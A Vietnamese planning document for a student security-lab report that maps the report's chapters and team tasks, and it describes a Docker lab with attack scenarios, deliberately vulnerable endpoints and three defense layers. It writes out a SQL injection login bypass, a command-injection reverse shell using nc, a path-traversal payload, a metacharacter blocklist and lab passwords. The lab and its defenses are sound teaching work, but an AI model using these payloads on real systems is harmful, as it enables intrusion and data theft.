# KẾ HOẠCH PHÂN CÔNG & FULL CONTEXT HOÀN THIỆN BÁO CÁO PBL4 (`baocao(main).docx`)

> **Đề tài:** Nghiên cứu và triển khai mô hình phòng thủ đa lớp kết hợp trực quan hóa sự kiện thời gian thực cho kiến trúc Client-Server  
> **Sinh viên thực hiện:**
> - **TV1:** Trần Thị Hạnh Nguyên (`102240154` — Lớp `24T_DT3`)
> - **TV2:** Lê Minh Trí (`102240170` — Lớp `24T_DT3`)
> - **TV3:** Ngô Quốc Hoàng Trung (`102240172` — Lớp `24T_DT3`)
> **Giảng viên hướng dẫn:** TS. Nguyễn Năng Hùng Vân  
> **Mục tiêu của file này:** Cung cấp **100% Context (Bối cảnh dự án, Hiện trạng file `baocao(main).docx`, Chuẩn format từ 2 báo cáo mẫu, Kiến trúc kỹ thuật từ Source Code và Bảng chia việc chi tiết cho Nguyên – Trí – Trung)** để bất kỳ thành viên nào hoặc **AI Agent** nào khi pull repo về chỉ cần đọc file này là hiểu toàn bộ và bắt tay vào viết ngay mà không cần đọc lại 2 file PDF mẫu nặng.

---

## PHẦN 1. CONTEXT HIỆN TRẠNG CỦA FILE `docs/baocao/baocao(main).docx`

AI Agent cần nắm rõ file `docs/baocao/baocao(main).docx` hiện tại đang ở trạng thái **bản thảo hoàn thành khoảng 40%**, cụ thể như sau:

### 1.1. Những phần ĐÃ CÓ trong `baocao(main).docx`
* **Trang bìa & Mục lục sơ bộ:** Đã có tên trường, khoa, tên đề tài, bảng 3 thành viên (Nguyên, Trí, Trung), tên GVHD (TS. Nguyễn Năng Hùng Vân).
* **Chương 1 (Mới có 1.1 và 1.2):**
  * `1.1. Mô hình TCP/IP`: Tổng quan và 4 tầng (Ứng dụng, Giao vận, Mạng, Truy cập mạng).
  * `1.2. Tổng quan về lập trình mạng`: Khái niệm Socket (`1.2.1`), Mô hình Client – Server (`1.2.2`), Lập trình mạng với TCP (`1.2.3` — đã có 1 đoạn ngắn liên hệ tới `ElectroShop`, `God View`, `Socket.IO` và kịch bản `S2`).
* **Chương 2 (Đã có khung từ 2.1 đến 2.4 nhưng thông số chưa khớp hoàn toàn với code cuối):**
  * `2.1. Mô tả bài toán`: Đã chia 4 phân hệ (`2.1.1 Client`, `2.1.2 Target Server`, `2.1.3 Hacker`, `2.1.4 God-View Monitor`).
  * `2.2. Phân tích hệ thống`: Đã có Yêu cầu chức năng/phi chức năng (`2.2.1`), Bảng tổng hợp Use-case `UC01`–`UC05` và 5 bảng đặc tả Use-case (`2.2.2`), tiêu đề chỗ đặt Sơ đồ tuần tự (`2.2.3`).
  * `2.3. Mô tả thuật toán`: Đã có mục `2.3.1` (Phân tích nhật ký theo cửa sổ trượt + Pseudocode), `2.3.2` (Biên dịch luật `iptables` & `sysctl`), `2.3.3` (Bộ đệm vòng `Ring Buffer`).
  * `2.4. Phương án thực hiện`: Đã có mục `2.4.1` (Công nghệ Node.js/TypeScript + Linux) và `2.4.2` (Kiến trúc triển khai mạng LAN 2 máy + Bảng IP/Port).

### 1.2. Những LỖI & PHẦN THIẾU trong `baocao(main).docx` cần xử lý
1. **Dính văn bản nháp kế hoạch Tuần 1 ở nửa sau file (CẦN XÓA BỎ HOÀN TOÀN):**
   * Ngay sau mục `2.4.2` (từ đoạn cây thư mục `pbl4-security/` và tiêu đề *"1. Container và góc nhìn"*, *"TÀI LIỆU THIẾT KẾ KIẾN TRÚC HỆ THỐNG & GIAO THỨC TRUYỀN TIN"*, *"Quy trình Nối tiếp (Pipeline) - Kế hoạch Tuần 1"* cho đến hết file), toàn bộ phần này là tài liệu giao việc nội bộ hồi Tuần 1 với văn phong nói chuyện (*"Bạn mở tab App..."*, *"Trí kích hoạt..."*, *"Mẹo hiển thị cho Nguyên..."*) và dùng địa chỉ IP cũ (`172.20.0.x`). **Phải xóa sạch phần nháp này để thay bằng Chương 3 chuẩn.**
2. **Xung đột thông số kỹ thuật giữa Báo cáo và Source Code thực tế:**
   * Trong Chương 2 đang viết IP LAN `192.168.1.100`/`200` với các port `3000, 4000, 5000, 8080`, dung lượng `Ring Buffer` ghi là `200`, cây thư mục ghi là `pbl4-security/apps/...`.
   * Trong khi **Source Code thực tế** dùng Docker subnet `172.30.44.0/24` (ports nội bộ `4000, 8000, 9000` ánh xạ ra host `14000, 18000, 19090`), `RingBuffer` có dung lượng **`300`**, và cây thư mục gốc là `god-view/`, `target-app/`, `attacker/`, `integration/`, `shared/`, `scripts/`.
3. **Bị mất ký hiệu toán học/số liệu khi copy vào Word:**
   * Ở mục `2.2.1` (Yêu cầu phi chức năng): *"không vượt quá ."* -> bị mất số **`200ms`** (hoặc `< 500ms`).
   * Ở mục `2.3.1.1` & `2.2.2 (UC03)`: *"Sliding Time Window "* -> bị mất ký hiệu **`ΔT = 5 giây`**.
   * Ở mục `2.3.1.2` (Độ phức tạp thuật toán): *"Thời gian: cho thao tác tra cứu..."*, *"Không gian: với là số địa chỉ IP..."* -> bị mất công thức **`O(1)`** và **`O(N × K)`** với `N` và `K`.
   * Ở mục `2.3.2`: *"không vượt quá :"* -> bị mất **`50 gói/giây`**.
   * Ở mục `2.3.3`: *"Cơ chế Ring Buffer ():"*, *"loại bỏ ()"*, *"mỗi để cập nhật"*, *"mượt mà ."* -> bị mất **`Capacity = 300`**, **`O(1)`**, **`100ms`** và **`60 FPS`**.
4. **Thiếu Hình ảnh Sơ đồ thật trong Chương 1 & Chương 2:**
   * Các chỗ như `[Subtitle] Hình 2.1. Sơ đồ Use-case tổng quan...`, `Hình 2.2...`, `Hình 2.3...`, `Hình 2.4...` cần kiểm tra và chèn hình vẽ thật khớp 100% với hệ thống 4-Node hiện tại.
5. **Thiếu toàn bộ Phần Mở đầu, Chương 3, Kết luận, Tài liệu tham khảo và Phụ lục.**

---

## PHẦN 2. CONTEXT TỪ 2 FILE BÁO CÁO MẪU (`baocaomau(1).pdf` & `baocaomau(2).pdf`)

Để không phải đọc lại 2 file PDF nặng, các AI Agent cần tuân thủ chuẩn định dạng rút ra từ 2 báo cáo mẫu này:

### 2.1. Chuẩn bố cục PBL4 từ `baocaomau(1).pdf` (65 trang — Đồ án PBL4 mẫu của Khoa CNTT, ĐH Bách Khoa ĐN)
* **Header & Footer:**
  * Header: *`PBL4: DỰ ÁN HỆ ĐIỀU HÀNH VÀ MẠNG MÁY TÍNH`* (In nghiêng, đậm, có đường kẻ ngang bên dưới).
  * Footer: Bên trái ghi tên nhóm sinh viên (*`Trần Thị Hạnh Nguyên – Lê Minh Trí – Ngô Quốc Hoàng Trung`*), bên phải ghi số trang (có đường kẻ ngang phía trên).
* **Các phần trước Chương 1:**
  1. `MỤC LỤC`
  2. `DANH MỤC HÌNH VẼ` (và `DANH MỤC BẢNG BIỂU`)
  3. `DANH SÁCH PHÂN CÔNG NHIỆM VỤ`: Gồm 1 bảng chia việc cho từng thành viên + 1 mục *"Công cụ quản lý dự án"* giải thích nhóm phát triển theo mô hình Agile/Scrum kết hợp công cụ **Jira & GitHub** + 1 hình chụp màn hình bảng Jira/GitHub Board.
  4. `LỜI NÓI ĐẦU` (1 trang): Bối cảnh an ninh mạng, lý do thực hiện đề tài, tóm tắt nội dung báo cáo và lời cảm ơn GVHD **TS. Nguyễn Năng Hùng Vân**.
  5. `GIỚI THIỆU ĐỀ TÀI` (1 trang): Đặt vấn đề về rủi ro tấn công đa tầng (L2, L4, OS/Kernel, L7) trên kiến trúc Client-Server, mục tiêu xây dựng hệ thống **Phòng thủ đa lớp (3-Layer Defense-in-Depth)** kết hợp trạm giám sát trực quan thời gian thực **God-View SIEM**.
* **Cấu trúc 3 Chương bắt buộc:**
  * **CHƯƠNG 1. CƠ SỞ LÝ THUYẾT:** Trình bày lý thuyết nền tảng từ tổng quan (TCP/IP, Socket, Client-Server, TCP, WebSocket) đến chuyên sâu của đề tài (Linux Kernel `/proc`, ARP, SYN Backlog/SYN Cookies, `iptables`, `cgroups v2`, `ulimit`, lỗ hổng L7 SQLi/Command Injection/Path Traversal/DoS và mô hình Defense-in-Depth & Kill Chain).
  * **CHƯƠNG 2. PHÂN TÍCH VÀ THIẾT KẾ HỆ THỐNG:**
    * `2.1. Mô tả bài toán` (chức năng từng phân hệ).
    * `2.2. Phân tích hệ thống` (Yêu cầu chức năng/phi chức năng, Sơ đồ Use-case + Bảng đặc tả Use-case, Sơ đồ tuần tự, Thiết kế CSDL & JSON Schema).
    * `2.3. Mô tả thuật toán được sử dụng`: Mỗi thuật toán bắt buộc trình bày theo cấu trúc 4 mục: **Input** -> **Output** -> **Mã giả (Pseudocode)** -> **Độ phức tạp (Thời gian & Không gian)**.
    * `2.4. Phương án thực hiện` (Công nghệ/Ngôn ngữ lập trình + Kiến trúc hệ thống).
  * **CHƯƠNG 3. TRIỂN KHAI VÀ ĐÁNH GIÁ KẾT QUẢ:**
    * `3.1. Tổ chức cấu trúc thư mục`: Hình chụp cây thư mục + giải thích vai trò từng file/module chính.
    * `3.2. Triển khai các Module chính của hệ thống`: Chia từng module, trong mỗi module trình bày theo quy trình **Bước 1, Bước 2, Bước 3...** kèm đoạn **Code Snippet** ngắn gọn (10–25 dòng) trích từ source code thật.
    * `3.3. Thư viện và công cụ`: Liệt kê rõ các thư viện Backend, Frontend, Python, công cụ hệ thống Linux và công cụ đóng gói.
    * `3.4. Chương trình sau khi đóng gói`: Mô tả cấu trúc Docker Compose 4-Node (`compose.integration.yaml`) và CLI điều phối (`scripts/integration-lab.sh`).
    * `3.5. Kết quả thực thi`: Trình bày hình ảnh giao diện thực tế theo từng kịch bản (Bình thường -> Khi bị tấn công ở từng tầng -> Khi bật 3 lớp khiên phòng thủ -> Kiểm thử tự động).
  * **KẾT LUẬN VÀ HƯỚNG PHÁT TRIỂN:** Gồm 3 mục nhỏ: `1. Kết luận`, `2. Đánh giá ưu điểm, khuyết điểm` (chia rõ *Ưu điểm* và *Khuyết điểm*), `3. Hướng phát triển`.
  * **TÀI LIỆU THAM KHẢO:** Đánh số `[1], [2], [3]...` kèm link và ngày truy cập.
  * **PHỤ LỤC:** Link GitHub của dự án kèm hình ảnh mã **QR Code**.

### 2.2. Chuẩn bảng biểu chi tiết từ `baocaomau(2).pdf` (Báo cáo cũ của chính nhóm Nguyên – Trí – Trung)
* **Bảng đặc tả Use-case:** Trình bày dạng bảng có viền rõ ràng gồm: *Mã Use case, Tên Use case, Tác nhân, Mô tả, Tiền điều kiện, Luồng sự kiện chính (STT | Thực hiện bởi | Hành động), Luồng sự kiện thay thế/ngoại lệ, Điều kiện hậu*.
* **Bảng thiết kế CSDL & API:** Có cột *Tên trường, Kiểu dữ liệu, Mô tả, Ràng buộc, Ví dụ*.
* **Bảng kịch bản kiểm thử (Test Cases):** Có cột *Test Case ID, Mô tả (Description), Tiền điều kiện (Pre-conditions), Các bước thực hiện (Procedure), Kết quả kỳ vọng (Expected Results), Kết quả thực tế (Result: Pass)*.

---

## PHẦN 3. FULL CONTEXT KỸ THUẬT TỪ SOURCE CODE (CHEAT SHEET CHO CẢ 3 NGƯỜI & AI AGENT)

Mọi nội dung viết vào báo cáo phải khớp tuyệt đối với các thông số kỹ thuật thật trong repo dưới đây:

### 3.1. Kiến trúc 4-Node & Quy hoạch Mạng (`compose.integration.yaml`)
* **Mạng Docker Bridge cách ly:** Tên dự án `pbl4-integration`, mạng `lab`, subnet mặc định **`172.30.44.0/24`**.
* **4 Container / Node:**
  1. **`client` (`172.30.44.10`):** Chạy `python3 /integration/host_agent.py client` (đọc bảng ARP & TCP gửi về God-View mỗi 5s) và `node /integration/client.mjs` (gửi lưu lượng HTTP probe hợp lệ tới Target Server mỗi 3s). Có cấu hình `cgroup: private`.
  2. **`target` (`172.30.44.20`, cổng nội bộ `8000` -> cổng host `18000`, SSH cổng `22`):** Ứng dụng thương mại điện tử **ElectroShop** viết bằng **NestJS 12 (TypeScript)** + CSDL **SQLite WAL (`node:sqlite`)** tại `/data/target.sqlite`. Chạy song song `host_agent.py target-server` và `target-entrypoint.py` (khởi chạy `sshd` và NestJS server). Có quyền `cap_add: [NET_ADMIN]` và `cgroup: private` để thực thi Khiên L1, L2, L3.
  3. **`attacker` (`172.30.44.66`, cổng nội bộ `9000` -> cổng host `19090`, cổng Receiver S4 `9001`):** Trạm điều khiển tấn công viết bằng **TypeScript (Node.js HTTP Server)** kết hợp các worker **Python 3 / Scapy / Paramiko (`S1`–`S6`)** và công cụ khai thác L7 (`scripts/attack-l7.mjs`). Có `cap_drop: [ALL]`, `cap_add: [NET_RAW]`, `security_opt: [no-new-privileges:true]`. Xác thực bằng Bearer Token `ATTACKER_API_TOKEN`.
  4. **`godview` (`172.30.44.99`, cổng nội bộ `4000` -> cổng host `14000`):** Trung tâm giám sát **God-View SIEM** viết bằng **Express + Socket.IO** (`god-view/backend`) và giao diện **Protocol SIEM** (`god-view/frontend`) với đồ họa Isometric Canvas 60FPS, bộ đệm vòng `RingBuffer(300)` và bộ điều phối 3 lớp khiên `TargetDefense`.
* **Hỗ trợ triển khai 2 máy tính vật lý qua LAN / Wi-Fi Hotspot (`scripts/integration-lab.sh`):**
  * Lệnh `./scripts/integration-lab.sh lan <IP_WIFI_MAY_CHU>` tự động cấu hình `LAB_BIND_IP` để Máy 1 chạy Server + God-View và Máy 2 đóng vai Hacker/Client kết nối qua IP LAN thực tế.

### 3.2. Chi tiết 6 Kịch bản Tấn công Hạ tầng Mạng & HĐH (`attacker/` — TV2 Minh Trí)
Được định nghĩa trong `attacker/src/attacks/catalog.ts` và thực thi bởi các script Python trong `attacker/scripts/`:
1. **`S1` — Chuỗi SSH Lab (`ssh_chain.py`):** Kết nối SSH thật vào Target bằng credential trong `/run/lab-secrets`, lấy `UID/GID`, tạo tệp marker trong `/var/tmp/pbl4-lab`, đóng và mở lại kết nối SSH (reconnect), xóa bản sao audit do chính phiên chạy tạo ra.
2. **`S2` — TCP SYN Flood có giới hạn (`syn_flood.py`):** Dùng thư viện **Scapy** chế tạo và bắn gói tin raw TCP có cờ `SYN` tới cổng `8000` của Target với thông số cấu hình `pps` (`1..150` gói/giây, mặc định `50`) và `duration_sec` (`1..15` giây, mặc định `5`).
3. **`S3` — Cạn kiệt File Descriptor (`fd_exhaustion.py`):** Mở phiên SSH sang Target và khởi chạy tiến trình Python mở đồng thời tối đa `max_fds` (`8..256`, mặc định `128`) tệp trong `/var/tmp/pbl4-lab` trong `hold_sec` (`1..8` giây), đọc giới hạn thực tế từ `resource.RLIMIT_NOFILE` (`soft_limit`, `hard_limit`) và bắt mã lỗi hệ điều hành `EMFILE (Too many open files)`.
4. **`S4` — Truyền tệp mẫu / Data Exfiltration (`sample_transfer.py`):** Đọc tệp `sample.txt` (tối đa 4096 bytes) trong sandbox của Target qua SSH, truyền dữ liệu qua HTTP POST về cổng Receiver `:9001` của Attacker (`attacker/src/services/receiver.ts`) và đối chiếu toàn vẹn mã băm **SHA-256**.
5. **`S5` — ARP Spoofing L2 MitM (`network_replay.py`):** Đầu độc bảng ARP giữa Client (`.10`) và Target Server (`.20`) để chuyển hướng lưu lượng qua Hacker (`.66`), bóc tách thông tin đăng nhập HTTP (`username`, `password`, `JWT token`), và tự động khôi phục bảng ARP sau khi kết thúc (`duration_sec: 1..15`).
6. **`S6` — TCP RST Injection L4 (`network_replay.py`):** Bắt số thứ tự gói tin (`seq_num`) trên phiên kết nối TCP đang hoạt động giữa Client và Server rồi tiêm gói tin giả mạo có cờ `RST` (`max_rst: 1..5`) làm đứt kết nối `ESTABLISHED` tức thời.
* **Cơ chế Run Journal & Telemetry Outbox (`attacker/src/services/runs.ts`, `telemetry.ts`):**
  * Chỉ cho phép 1 kịch bản chạy tại một thời điểm (tránh nhiễu số liệu).
  * Ghi bền vững mọi sự kiện ra `.data/<run_id>.jsonl` và trạng thái cuối ra `.data/<run_id>.run.json`.
  * Hàng đợi `Outbox` giữ tối đa `500` sự kiện chờ gửi về `http://godview:4000/api/events/attack`, tự động retry với cùng `event_id` để God-View chống trùng lặp (idempotent deduplication).

### 3.3. Chi tiết Tiến trình `host_agent.py` thu thập Telemetry Nhân Linux (`integration/host_agent.py` — TV2 Minh Trí)
Chạy ngầm trên cả `client` và `target-server`, định kỳ mỗi 5 giây đọc trực tiếp hệ thống tệp ảo của Linux Kernel và gửi `POST /api/telemetry/host` về God-View:
* **Hàm `tcp_counts(proc)`:** Đọc `/proc/net/tcp` và `/proc/net/tcp6`, lấy cột trạng thái (cột thứ 4 dạng hex): `'01'` -> `tcp_established`, `'03'` -> `tcp_syn_recv`, `'06'` -> `tcp_time_wait`.
* **Hàm `neighbors(proc, roles, timestamp)`:** Đọc `/proc/net/arp`, kiểm tra cờ `0x2` (completed entry) và đối chiếu địa chỉ MAC thực tế với `HOST_AGENT_PEER_MAC` để phát hiện chính xác trạng thái bị đầu độc `spoofed: row["mac"] != peer_mac.lower()`.
* **Hàm `process_metrics(proc)`:** Duyệt toàn bộ `/proc/[0-9]*/status` để lấy `Name`, `Pid`, `PPid`, `Uid` dựng thành cấu trúc cây tiến trình đệ quy (`pstree`); đếm số lượng descriptor trong `/proc/[pid]/fd` (`open_fds`, `visible_fds_total`) và đọc `/proc/[pid]/limits` (dòng `Max open files`) để lấy `max_fds`.
* **Hàm `resource_metrics(cgroup)`:** Đọc `/sys/fs/cgroup/memory.current` để tính `ram_used_mb` và đọc `usage_usec` trong `/sys/fs/cgroup/cpu.stat` giữa 2 chu kỳ để tính `% CPU` thực tế.

### 3.4. Chi tiết Ứng dụng Mục tiêu `ElectroShop` & 5 Kịch bản Lỗ hổng L7 (`target-app/` — TV3 Hoàng Trung)
* **Cơ sở dữ liệu SQLite WAL (`target-app/server/src/database/database.service.ts`):**
  * Sử dụng `DatabaseSync` từ module chuẩn `node:sqlite`, bật `PRAGMA journal_mode = WAL;` và `PRAGMA foreign_keys = ON;`.
  * Gồm 4 bảng chính:
    1. `users` (`id`, `username`, `password`, `role`, `full_name`, `email`, `created_at`) — có tài khoản `admin` (`admin_secret_2026`), `engineer_user` (`pass123`), `student_lab` (`dut_pbl4`).
    2. `products` (`id`, `sku`, `name`, `category`, `price`, `stock`, `specs_json`, `image_url`, `description`, `badge`) — 8 linh kiện phần cứng (Arduino Uno R4, ESP32-S3, STM32F4, Cảm biến HC-SR04, BME280, Nguồn LM2596, Logic Analyzer, Raspberry Pi 5).
    3. `cart_items` (`id`, `session_id`, `product_id`, `quantity`, `added_at`).
    4. `documents` (`id`, `title`, `filename`, `category`, `file_size`, `access_level`, `description`) — gồm 4 Datasheet `PUBLIC` và 1 bản thiết kế tuyệt mật số 5 (`rd-confidential-hardware-blueprint.pdf`, `access_level = 'CONFIDENTIAL'`).
* **5 Kịch bản Lỗ hổng L7 (Tắt Khiên L3 = Khai thác thành công | Bật Khiên L3 = Chặn đứng):**
  1. **SQL Injection (`POST /api/auth/login` - `auth.service.ts`):**
     * *Khi `anti_sqli = false`:* Ghép chuỗi trực tiếp `SELECT ... FROM users WHERE username = '${dto.username}' AND password = '${dto.password}'`. Payload `admin' --` đăng nhập thẳng vào tài khoản Admin và nhận JWT Token có hạn 30 ngày.
     * *Khi `anti_sqli = true`:* Dùng Prepared Statement `this.db.query('SELECT ... WHERE username = ? AND password = ?', [dto.username, dto.password])` -> Trả về `401 Unauthorized`.
  2. **Brute-Force Login (`POST /api/auth/login` - `dynamic-rate-limit.guard.ts`):**
     * *Khi `rate_limit = false`:* Cho phép thử mật khẩu liên tục không giới hạn.
     * *Khi `rate_limit = true`:* `DynamicRateLimitGuard` lưu mảng `timestamps` theo từng IP trong cửa sổ trượt `windowMs = 5000ms`. Nếu vượt quá `maxRequests = 10`, chặn ngay với mã **`429 Too Many Requests`** (`shield: 'L3_RATE_LIMIT_ACTIVE'`).
  3. **OS Command Injection & Reverse Shell (`GET /api/system/network-ping?host=...` - `system.controller.ts`):**
     * *Khi `input_sanitization = false`:* Truyền thẳng `host` vào `execAsync("ping -c 1 " + host)`. Hacker truyền `127.0.0.1; id` hoặc `127.0.0.1; nc -e /bin/sh 172.30.44.66 4444` để thực thi lệnh hệ điều hành và mở Reverse Shell.
     * *Khi `input_sanitization = true`:* Kiểm tra danh sách ký tự nguy hiểm `[';', '|', '&', '`', '$', '(', ')', '>', '<', '\n']` -> Chặn ngay với mã **`400 Bad Request`** (`shield: 'L3_COMMAND_INJECTION_BLOCKED'`).
  4. **Path Traversal & Rò rỉ tài liệu mật (`GET /api/files/download?name=...` & `GET /api/documents/5/download` - `files.service.ts`, `documents.service.ts`):**
     * *Khi `input_sanitization = false`:* `path.resolve(this.publicDir, filename)` cho phép payload `../../etc/passwd` thoát khỏi thư mục public; đồng thời cho phép tải tài liệu mật số 5 (`CONFIDENTIAL`).
     * *Khi `input_sanitization = true`:* Phát hiện `..`, `/`, `\` trong tên file -> Chặn **`400 Bad Request`** (`shield: 'L3_INPUT_SANITIZATION_ACTIVE'`); chặn tải tài liệu `CONFIDENTIAL` với mã **`403 Forbidden`**.
  5. **Heavy CPU Exhaustion DoS (`GET /api/reports/analytics?iterations=500000` - `reports.service.ts`):**
     * Thực hiện vòng lặp tính mã băm `SHA-256` nối tiếp lên tới `2.000.000` vòng làm nghẽn CPU. Khi bật `rate_limit = true`, `DynamicRateLimitGuard` cắt luồng flood với mã **`429 Too Many Requests`**.

### 3.5. Chi tiết Phễu Phòng thủ 3 Lớp (3-Layer Defense-in-Depth)
1. **Khiên Lớp 1 — Network Layer (`target-app/defense/l1-enable.sh` & `integration/shield-l1.yaml`):**
   * Thiết lập Static ARP khóa cứng ánh xạ IP–MAC của Client và Server: `arp -i eth0 -s <IP> <MAC>` hoặc `ip neigh replace <IP> lladdr <MAC> dev eth0 nud permanent`.
   * Tạo chain `SYN_FLOOD_LIMIT` trong `iptables`: giới hạn tốc độ gói `SYN` mới vào cổng `8000` ở mức `50/s` (burst `100`), vượt ngưỡng lập tức `DROP`.
2. **Khiên Lớp 2 — OS & Kernel Layer (`target-app/defense/l2-enable.sh` & `integration/shield-l2.yaml`):**
   * Bật SYN Cookies trong nhân Linux: `sysctl -w net.ipv4.tcp_syncookies=1` và `net.ipv4.tcp_max_syn_backlog=128`.
   * Giới hạn số lượng File Descriptors tối đa của user `lab` trong `/etc/security/limits.d/99-pbl4-l2.conf`: `soft nofile 256`, `hard nofile 512`.
   * Áp dụng hạn ngạch `cgroups v2`: `cpu.max = "50000 100000"` (50% CPU), `memory.max = "256M"`, `pids.max = "50"` (chống Fork Bomb).
   * Khóa shell đăng nhập của service user: `usermod -s /sbin/nologin <user>`.
3. **Khiên Lớp 3 — Application Layer L7 (`target-app/server/src/modules/defense/defense.service.ts`):**
   * Quản lý 4 cờ trạng thái trong RAM (`l3_master`, `anti_sqli`, `rate_limit`, `input_sanitization`), cho phép bật/tắt tức thời qua REST API `POST /api/defense/toggle` hoặc `POST /api/defense/set` mà không cần khởi động lại máy chủ.

### 3.6. Chi tiết Trung tâm Giám sát `God-View SIEM` (`god-view/` — TV1 Hạnh Nguyên)
* **Backend Ingestion Hub (`god-view/backend/src/server.ts`):**
  * Lưu trữ tối đa **`300` bản tin** gần nhất trong RAM bằng cấu trúc **`RingBuffer<TelemetryLog>`** (`ring-buffer.ts`).
  * Nhận 3 nguồn dữ liệu:
    1. `POST /api/telemetry`: Bản tin HTTP/L7 từ `TelemetryInterceptor` của Target Server.
    2. `POST /api/telemetry/host`: Bản tin thông số Kernel (`/proc/net/tcp`, `/proc/net/arp`, `pstree`, `lsof`, `cgroups`) từ `host_agent.py` trên Client & Target.
    3. `POST /api/events/attack`: Bản tin sự kiện tấn công chuẩn hóa từ Attacker Controller (được kiểm tra JSON Schema bằng thư viện **Ajv**).
  * Tự động suy luận tiến trình **Cyber Kill Chain 5 giai đoạn** (`updateKillChainStageFromTag`):
    * Stage 1 (`RECON_MITM` - L2): `ARP_SPOOF`
    * Stage 2 (`L7_AUTH_BYPASS` - L7): `SQL_INJECTION`, `BRUTE_FORCE`
    * Stage 3 (`OS_REVERSE_SHELL` - OS): `COMMAND_INJECTION`, `REVERSE_SHELL`
    * Stage 4 (`DATA_EXFILTRATION` - L7): `PATH_TRAVERSAL`, `S4 Sample Exfiltration`
    * Stage 5 (`SYN_FD_IMPACT` - L4/OS): `SYN_FLOOD`, `FD_EXHAUSTION`, `RST_INJECTION`
  * Cung cấp API **Reset Lab 1-Chạm (`POST /api/lab/reset`)**: Đồng thời gọi `POST /api/system/reset` trên Target Server (khôi phục CSDL SQLite, xóa bộ đếm Rate Limit, tắt cờ Khiên L3), tắt Khiên L1 & L2, xóa sạch `RingBuffer`, khôi phục bảng ARP sạch, cây `pstree` sạch và đưa 5 bước Kill Chain về `IDLE` trong `< 3 giây`.
* **Frontend Protocol SIEM (`god-view/frontend/app.js`, `index.html`):**
  * **Sơ đồ Isometric 4-Node Canvas 60FPS:** Vẽ 4 nút (`Client .10`, `Target Server .20`, `Hacker .66`, `God-View .99`), hiệu ứng hạt gói tin bay theo đường cong Bezier. Khi bật Khiên L1/L2/L3, hiển thị **3 vòng khiên đồng tâm** quanh Target Server ở bán kính `152px` (L1), `126px` (L2), `98px` (L3); gói tin tấn công chạm vòng khiên sẽ nổ tia lửa và **dội ngược lại (Bounce-Back Recoil)**.
  * **6 Bảng Giám sát Chuyên sâu (Tab `L2/L4 & OS/L7 INSPECTOR`):**
    1. `ARP Cache Table` (báo đỏ `POISONED` khi MAC bị giả mạo).
    2. `MitM Credential Sniffer` (hiển thị gói tin bị bắt lén gồm `username`, `password`, `JWT Bearer`).
    3. `SYN_RECV Backlog Sparkline & TCP RST Counter`.
    4. `OS Process Tree (pstree)` (tô đỏ nhánh tiến trình độc hại `/bin/sh -> nc -e /bin/sh`).
    5. `lsof File Descriptors Gauge` (đồng hồ đo `open_fds / max_fds`, chuyển sang `WARNING` khi $\ge 55\%$ và `EXHAUSTED` khi $\ge 85\%$).
    6. `L7 Security Alerts` (danh sách cảnh báo thời gian thực và 5 bộ đếm `SQLi`, `Brute-force`, `Cmd Injection`, `Path Traversal`, `Heavy DoS`).

---

## PHẦN 4. CẤU TRÚC MỤC LỤC CHUẨN CỦA `baocao(main).docx` (THEO `baocaomau(1).pdf`)

```text
TRANG BÌA
MỤC LỤC
DANH MỤC HÌNH VẼ
DANH MỤC BẢNG BIỂU
DANH SÁCH PHÂN CÔNG NHIỆM VỤ
LỜI NÓI ĐẦU
GIỚI THIỆU ĐỀ TÀI

CHƯƠNG 1. CƠ SỞ LÝ THUYẾT
  1.1. Mô hình TCP/IP (Đã có)
  1.2. Tổng quan về lập trình mạng (Đã có 1.2.1 -> 1.2.3)
    1.2.4. Giao tiếp thời gian thực với WebSocket và Socket.IO (Bổ sung - Nguyên)
  1.3. Cơ chế mạng và quản lý tài nguyên trong nhân hệ điều hành Linux (Bổ sung - Trí)
    1.3.1. Giao thức ARP và lỗ hổng đầu độc bảng ARP (ARP Spoofing / MitM)
    1.3.2. Hàng đợi kết nối TCP (SYN Backlog), cơ chế SYN Cookies và tiêm cờ TCP RST
    1.3.3. Hệ thống tệp ảo /proc, giới hạn File Descriptor (ulimit/lsof) và cgroups v2
    1.3.4. Kiến trúc tường lửa nhân Linux Netfilter / iptables
  1.4. Các lỗ hổng bảo mật tầng ứng dụng (Layer 7) và cơ chế phòng vệ (Bổ sung - Trung)
    1.4.1. Tấn công SQL Injection và cơ chế Prepared Statements
    1.4.2. Tấn công OS Command Injection, Reverse Shell và Path Traversal
    1.4.3. Tấn công Brute-force, L7 Heavy CPU DoS và cơ chế Dynamic Rate Limiting
  1.5. Mô hình Phòng thủ chiều sâu 3 lớp (Defense-in-Depth) và Cyber Kill Chain (Bổ sung - Nguyên)

CHƯƠNG 2. PHÂN TÍCH VÀ THIẾT KẾ HỆ THỐNG
  2.1. Mô tả bài toán (Chuẩn hóa theo 4 phân hệ thực tế: Client, Target ElectroShop, Attacker S1-S6/L7, God-View SIEM)
  2.2. Phân tích hệ thống
    2.2.1. Yêu cầu hệ thống (Điền lại các thông số bị khuyết)
    2.2.2. Sơ đồ Use-case tổng quan và đặc tả các Use-case tiêu biểu
    2.2.3. Sơ đồ tuần tự (Sequence Diagrams)
    2.2.4. Thiết kế cơ sở dữ liệu ứng dụng ElectroShop và Hợp đồng dữ liệu Telemetry JSON Schema (Bổ sung mới)
  2.3. Mô tả thuật toán được sử dụng
    2.3.1. Thuật toán trích xuất Telemetry nhân Linux (/proc, lsof, pstree, cgroups) và kiểm chứng ARP (Trí)
    2.3.2. Thuật toán phát hiện tấn công tầng ứng dụng (TelemetryInterceptor) và Giới hạn tần suất động (DynamicRateLimitGuard) (Trung)
    2.3.3. Cơ chế thực thi Phễu Phòng thủ 3 Lớp (L1 Network, L2 OS/Kernel, L3 Application) (Trí & Trung)
    2.3.4. Thuật toán Bộ đệm vòng RingBuffer(300), Tự động suy luận 5 bước Kill Chain và Đồ họa hạt 60FPS (Nguyên)
  2.4. Phương án thực hiện
    2.4.1. Công nghệ và ngôn ngữ lập trình
    2.4.2. Kiến trúc triển khai hệ thống (4-Node Docker 172.30.44.0/24 & Mô hình 2 máy LAN/Hotspot)

CHƯƠNG 3. TRIỂN KHAI VÀ ĐÁNH GIÁ KẾT QUẢ (Viết mới hoàn toàn, thay thế phần nháp Tuần 1 ở cuối file)
  3.1. Tổ chức cấu trúc thư mục dự án (Trung)
  3.2. Triển khai các Module chính của hệ thống
    3.2.1. Module ứng dụng mục tiêu ElectroShop và Khiên phòng thủ Lớp 3 (L7 Application Shield) (Trung)
    3.2.2. Module điều khiển tấn công (Attacker S1–S6), Host Telemetry Agent và Khiên Lớp 1 & Lớp 2 (Trí)
    3.2.3. Module trung tâm giám sát God-View SIEM, Kill Chain 5 giai đoạn và Reset Lab 1-Chạm (Nguyên)
